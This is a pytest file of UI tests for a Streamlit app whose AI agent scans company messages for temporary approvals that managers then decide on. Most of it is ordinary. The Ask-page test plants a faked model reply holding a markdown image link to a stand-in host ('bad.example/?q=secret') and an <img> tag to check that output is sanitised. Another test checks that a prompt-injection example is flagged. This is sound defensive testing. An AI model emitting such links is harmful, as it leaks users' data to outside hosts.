"""UI tests with Streamlit's AppTest."""
import re

import pytest
from langgraph.checkpoint.memory import InMemorySaver
from streamlit.testing.v1 import AppTest, element_tree

from agent import ai, ask, company, first_scan, jobs, scan, settings, upload
from agent.terms import END, EXTEND, KEEP
from tests.conftest import PreparedAI
from tests.test_agent import FEMI, GRACE, MAYA, RAVI, ends_on
from tests.test_own_data import JONAS, finds_one

HANNAH = "Hannah Lindqvist"                     # managing director of the demo company
PAGES = sorted(path.stem for path in (settings.PROJECT / "screens").glob("*.py") if path.stem != "common")
NEEDS_A_SCAN = {"dashboard", "decisions", "approvals", "ask"}


@pytest.fixture(autouse=True)
def like_a_browser(monkeypatch):
    """Patch two AppTest issues: empty segmented controls, and widgets that no longer exist."""
    def chosen(self):
        value = self.root.session_state[self.id] if self._value is None else self._value
        return value if isinstance(value, list) else [] if value is None else [value]

    def state_or_nothing(node, original=element_tree.get_widget_state):
        try:
            return original(node)
        except KeyError:
            return None

    monkeypatch.setattr(element_tree.ButtonGroup, "value", property(chosen))
    monkeypatch.setattr(element_tree, "get_widget_state", state_or_nothing)


# --- Helpers ---

def fine(app):
    """Check that the page has no errors or stray values."""
    assert not app.exception, app.exception[0].value
    assert not [block for block in app.markdown if block.value.strip("`") in ("None", "True", "False")]
    return app


def open_app(viewer=None, page=None, place="demo", **more):
    app = AppTest.from_file(str(settings.PROJECT / "app.py"), default_timeout=30)
    for name, value in {"company": place, "viewer": viewer, **more}.items():
        if value:
            app.session_state[name] = value
    app.run()
    return go_to(app, page) if page else fine(app)


def go_to(app, page):
    return fine(app.switch_page(f"screens/{page}.py").run())


def words(app):
    """Return the text of all HTML elements."""
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", " ".join(block.proto.body for block in app.get("html"))))


def named(kind, label):
    return next(one for one in kind if one.label == label)


def people(app):
    return named(app.sidebar.selectbox, "Viewing as")


def view_as(app, person):
    return fine(people(app).set_value(person).run())


def pick(app, approval):
    """Select an approval in the list."""
    return fine(named(app.radio, "Choose one").set_value(approval).run())


def choose(app, approval, choice):
    pick(app, approval)
    return fine(app.button_group(key=f"choice-{approval}").set_value([choice]).run())


def press(app, button):
    fine(button.click().run())
    return fine(app.run())                      # run again to remove elements of the old page


def confirm(app, approval):
    return press(app, app.button(key=f"confirm-{approval}"))


# --- Pages ---

@pytest.mark.parametrize("page", PAGES)
def test_every_page_opens_for_everyone(page, monkeypatch):
    monkeypatch.setattr(ai, "local_models", lambda: None)       # skips a 2 second timeout
    app = open_app(page=page)
    assert people(app).value == HANNAH          # default user
    for person, row in company.staff().items():
        if not row["left_on"]:
            view_as(app, person)


@pytest.mark.parametrize("page", PAGES)
def test_every_page_opens_before_the_first_scan(page, monkeypatch):
    monkeypatch.setattr(first_scan, "unpack", lambda: None)
    app = open_app(page=page)
    assert ("Nothing has been read yet" in words(app)) == (page in NEEDS_A_SCAN)


def test_the_menu_shows_how_much_there_is_to_do():
    app = open_app(MAYA)
    before = people(app)
    assert "Maya Fernandes (2 to do)" in before.options
    assert "My decisions :red-badge[2]" in [link.proto.label for link in app.get("page_link")]
    go_to(app, "decisions")
    confirm(choose(app, "M01", END), "M01")
    after = people(app)
    # The key must change, because browsers cache the options.
    assert after.key != before.key and after.value == MAYA and "Maya Fernandes (1 to do)" in after.options
    view_as(app, GRACE)
    assert people(app).key == after.key and people(app).value == GRACE
    assert "Grace, 2 temporary approvals need your decision" in words(app)


def test_the_dashboard_follows_the_decisions():
    app = open_app()
    text = words(app)
    assert "All temporary approvals at Brightfen Packaging" in text
    assert "$202,080" in text and "$10,040" in text and "9 of 15 approvals" in text
    view_as(go_to(app, "decisions"), MAYA)
    confirm(choose(app, "M01", END), "M01")
    text = words(view_as(go_to(app, "dashboard"), HANNAH))
    assert "$5,040 a month. $5,000 a month stops after decisions" in text and "8 of 15 approvals" in text


# --- Decisions ---

def test_a_decision_from_start_to_finish():
    app = open_app(MAYA, "decisions")
    assert "Maya, 2 temporary approvals need your decision" in words(app) and "$150,000" in words(app)
    choose(app, "M01", END)
    assert "The last day is 28 February 2027" in words(app)
    assert ends_on("B-101") is None                                 # the preview does not change anything
    confirm(app, "M01")
    assert str(ends_on("B-101")) == "2027-02-28"
    assert "Maya, 1 temporary approval needs your decision" in words(app)
    app.radio[0].set_value("Decided").run()
    assert "You ended this" in words(fine(app)) and "$5,000 until 28 February 2027" in words(app)
    press(app, app.button(key="back-M01"))
    assert ends_on("B-101") is None and "Maya, 2 temporary approvals" in words(app)


def test_an_empty_page_says_where_the_decisions_are():
    app = open_app(page="decisions")
    assert "Nothing needs your decision, Hannah" in words(app) and "Right now, 5 colleagues have something to decide." in words(app)


def test_the_note_follows_the_choice():
    app = open_app(GRACE, "decisions")
    confirm(choose(app, "M13", END), "M13")
    view_as(app, FEMI)
    assert "Femi, you have 1 message" in words(app)
    app.text_area[0].set_value("I planned my rent with this money.")
    press(app, named(app.button, "Raise a concern"))
    assert ends_on("P-301") is None and "You raised a concern" in words(app)
    assert "A colleague raised a concern" in words(view_as(app, RAVI)) and FEMI not in words(app)     # the name is not shown

    pick(view_as(app, GRACE), "M13")
    assert "I planned my rent with this money." in words(app)
    choose(app, "M13", END)
    assert "We plan to stop it" in app.text_area[0].value
    choose(app, "M13", KEEP)
    assert "It stays, with no end date" in app.text_area[0].value   # uses the note for the current choice
    assert app.button(key="confirm-M13").click().run().error        # needs an answer first
    app.text_area(key="answer-M13").set_value("You are right. We will keep it.").run()
    confirm(app, "M13")
    assert "You are right. We will keep it." in words(view_as(app, FEMI))
    assert "It stays, with no end date" in words(view_as(app, RAVI))


def test_an_extension_needs_a_date():
    app = choose(open_app("Arjun Mehta", "decisions"), "M06", EXTEND)
    assert not [button for button in app.button if button.key == "confirm-M06"]
    app.date_input(key="date-M06").set_value(company.today().replace(year=2027)).run()
    confirm(app, "M06")
    app.radio[0].set_value("Decided").run()
    assert "You extended this" in words(app)


def test_a_warning_is_on_the_card():
    assert "seems to give orders to an AI" in words(pick(open_app(MAYA, "decisions"), "M01"))


def test_another_page_can_open_a_certain_decision():
    app = open_app("Arjun Mehta", "decisions", open_approval="M06")
    assert named(app.radio, "Choose one").value == "M06" and "Sam Doyle" in words(app)


# --- List and audit log ---

def test_pay_and_access_stay_private():
    assert "You and your team have no temporary approvals" in words(open_app("Mei Tanaka", "approvals"))
    app = open_app(page="approvals")
    assert len(app.dataframe[0].value) == 15
    shown = view_as(app, MAYA).dataframe[0].value
    assert not any("allowance" in title or "access" in title for title in shown["Approval"])
    assert shown["Cost so far ($)"].sum() == 167_280 and "$167,280" in words(go_to(app, "dashboard"))


def test_the_filters_of_the_list():
    app = open_app(page="approvals")
    app.text_input[0].set_value("corvane").run()
    assert list(fine(app).dataframe[0].value["Approval"]) == ["Corvane Retail: 10% discount"] and "1 of 15 approvals" in words(app)
    app.text_input[0].set_value("").run()
    named(app.multiselect, "State").set_value(["Ends soon"]).run()
    assert {state for [state] in fine(app).dataframe[0].value["State"]} == {"Ends soon"}
    named(app.multiselect, "Kind").set_value(["system access"]).run()
    app.text_input[0].set_value("nobody").run()
    assert "Nothing fits these filters" in words(fine(app)) and not app.dataframe


def test_the_audit_log_shows_what_people_did():
    app = open_app(MAYA, "decisions")
    confirm(choose(app, "M01", END), "M01")
    assert "Decided to end" in words(go_to(app, "audit_log"))
    named(app.multiselect, "Who").set_value(["Agent"]).run()
    assert "Decided to end" not in words(fine(app)) and "Read 39 messages" in words(app)
    assert "Decided to end" not in words(view_as(app, "Tom Okafor"))


# --- AI pages ---

def test_the_test_page_shows_what_the_ai_found(monkeypatch):
    reading = {"writer_is": "giving an approval", "temporary_approvals": [{
        "quote": "I'm fine with 7% off for them until the end of April 2027.", "kind": "customer discount",
        "given_to": "Tessaly Gifts", "what": "7% off", "approved_by": "Maya", "starts_on": "",
        "end_words": "until the end of April 2027", "end_date": "2027-04-30", "end_event": ""}]}
    monkeypatch.setitem(ai.CHOICES, "local", lambda: PreparedAI(lambda *_: reading))
    app = open_app(page="try_message")
    named(app.button, "Read it").click().run()
    assert "Tessaly Gifts" in words(app) and "30 April 2027" in words(app) and not app.warning

    # A prompt injection is not accepted, even if the model finds an approval.
    app.button_group(key="example").set_value(["A trick"]).run()
    named(app.button, "Read it").click().run()
    assert "seems to give orders to an AI" in app.warning[0].value and "Only people who work at" in words(app)


def test_a_question_and_its_answer(monkeypatch, quick_search):
    monkeypatch.setattr(ask, "conversation", ask.questions.compile(checkpointer=InMemorySaver()))
    writes = ["$150,000 was given away to Corvane Retail [1]. ![x](http://bad.example/?q=secret) <img src=x>"]
    prepared = PreparedAI(lambda form, *_: {"wants": ask.TO_KNOW} if form is ask.Wants else {"answer": "yes"}, writes=writes)
    monkeypatch.setitem(ai.CHOICES, "local", lambda: prepared)
    app = open_app(MAYA, "ask")
    app.chat_input[0].set_value("How much did we lose with Corvane?").run()
    fine(app.run())
    assert "How much did we lose with Corvane?" in words(app) and "$150,000 was given away to Corvane Retail" in words(app)
    everything = " ".join(block.proto.body for block in app.get("html"))
    assert "<img" not in everything and 'src="http' not in everything           # no images or external links
    assert "How much did we lose" not in words(view_as(app, GRACE))             # conversations are private


def test_a_clear_message_when_the_ai_is_off(monkeypatch):
    monkeypatch.setattr(settings, "OLLAMA_URL", "http://127.0.0.1:9")
    app = open_app(page="try_message")
    named(app.button, "Read it").click().run()
    assert "Open the Ollama app" in app.error[0].value
    assert "Ollama is not running" in words(go_to(app, "ai_model"))
    app.radio(key="pick-ai").set_value("claude").run()
    assert "Messages are sent to Anthropic" in words(go_to(app, "try_message"))        # shown on all pages


# --- Own company ---

def test_your_own_company_starts_with_your_files():
    app = open_app(page="dashboard", place="mine")
    assert "Company data" in words(app) and "Upload the table “Staff”." in words(app)   # opens on the data page
    app = open_app(page="data", place="mine")
    assert "Delete my data" not in [button.label for button in app.button]               # nothing to delete
    upload.receive("rules.md", b"# Rules\n## Notice\nTwo weeks.")
    app.run()
    assert named(app.button, "Fill in the sample company for me").disabled               # would overwrite the uploaded file
    upload.remove_everything()
    app.run()
    press(app, named(app.button, "Fill in the sample company for me"))
    text = words(app)
    assert "Delete my data" in [button.label for button in app.button]
    assert "Everything is there" in text and "This is still missing" not in text and "sample rows" in text
    assert upload.opens_first() == settings.MINE                                         # opened on the next start
    assert "Nothing has been read yet" in words(go_to(app, "dashboard"))


def test_every_company_and_the_sample_can_be_downloaded():
    def downloads(app):
        return [button.proto.label for button in app.get("download_button")]
    both = ["One Excel file", "CSV and text files"]
    assert downloads(open_app(page="data")) == both                         # demo company, no uploads yet
    app = open_app(page="data", place="mine")
    assert downloads(app) == [*both, "Sample as one Excel file", "Sample as CSV and text files", *["Sample file"] * 8]
    press(app, named(app.button, "Fill in the sample company for me"))
    assert downloads(app)[:4] == both * 2


def test_a_scan_of_your_own_company(monkeypatch, quick_search):
    monkeypatch.setitem(ai.CHOICES, "local", lambda: PreparedAI(finds_one))
    upload.fill_in_the_sample()
    app = open_app(page="data", place="mine")
    named(app.button, "Start the scan").click().run()
    jobs._jobs[settings.MINE].thread.join(60)
    fine(app.run())
    assert "The scan is up to date" in words(app)
    app = open_app(page="dashboard", place="mine")
    assert people(app).value == "Clara Benning" and "All temporary approvals at Fennwick Coffee" in words(app)
    assert "1 of 1 approval" in words(app)
    assert "Harbour Cafe: 12% discount" in words(view_as(go_to(app, "decisions"), JONAS))
    for page in PAGES:
        go_to(app, page)

    # Switch to the other company.
    named(app.sidebar.selectbox, "Company").set_value("demo").run()
    app = go_to(app, "dashboard")
    assert people(app).value == HANNAH and "$202,080" in words(app) and "Harbour Cafe" not in words(app)


def test_the_settings_of_your_own_company():
    upload.fill_in_the_sample()
    app = open_app(page="data", place="mine")
    assert not [button for button in app.button if button.label == "Save the settings"]     # no changes yet
    named(app.text_input, "Name of your company").set_value("Bean & Co").run()
    named(app.text_input, "Currency sign").set_value("€").run()
    named(app.button_group, "Places that the agent may read").set_value(["Sales mailbox"]).run()
    press(app, named(app.button, "Save the settings"))
    known = upload.profile(settings.MINE)
    assert (known["name"], known["currency"], known["agreed_sources"]) == ("Bean & Co", "€", ["Sales mailbox"])
    assert "Bean &amp; Co" in " ".join(block.proto.body for block in app.get("html"))


def test_the_files_stay_as_they_are_during_a_scan():
    upload.fill_in_the_sample()
    jobs._jobs[settings.MINE] = jobs.Job(settings.MINE)         # never started, acts as a running scan
    try:
        app = open_app(page="data", place="mine")
        assert "The agent is reading" in words(app)
        assert all(button.disabled for button in app.button if button.label in ("Edit", "Delete my data", "Fill in the sample company for me"))
        assert not named(open_app(page="data").button, "Start the demo again").disabled      # the demo is not locked
    finally:
        jobs.forget(settings.MINE)


def test_the_app_opens_the_company_that_was_used_last():
    upload.fill_in_the_sample()
    app = open_app()
    named(app.sidebar.selectbox, "Company").set_value("mine").run()
    assert "Fennwick Coffee" in words(fine(app.run()))
    assert "Fennwick Coffee" in words(open_app(place=None))
    assert scan.last_scan()                     # the test itself still uses the demo
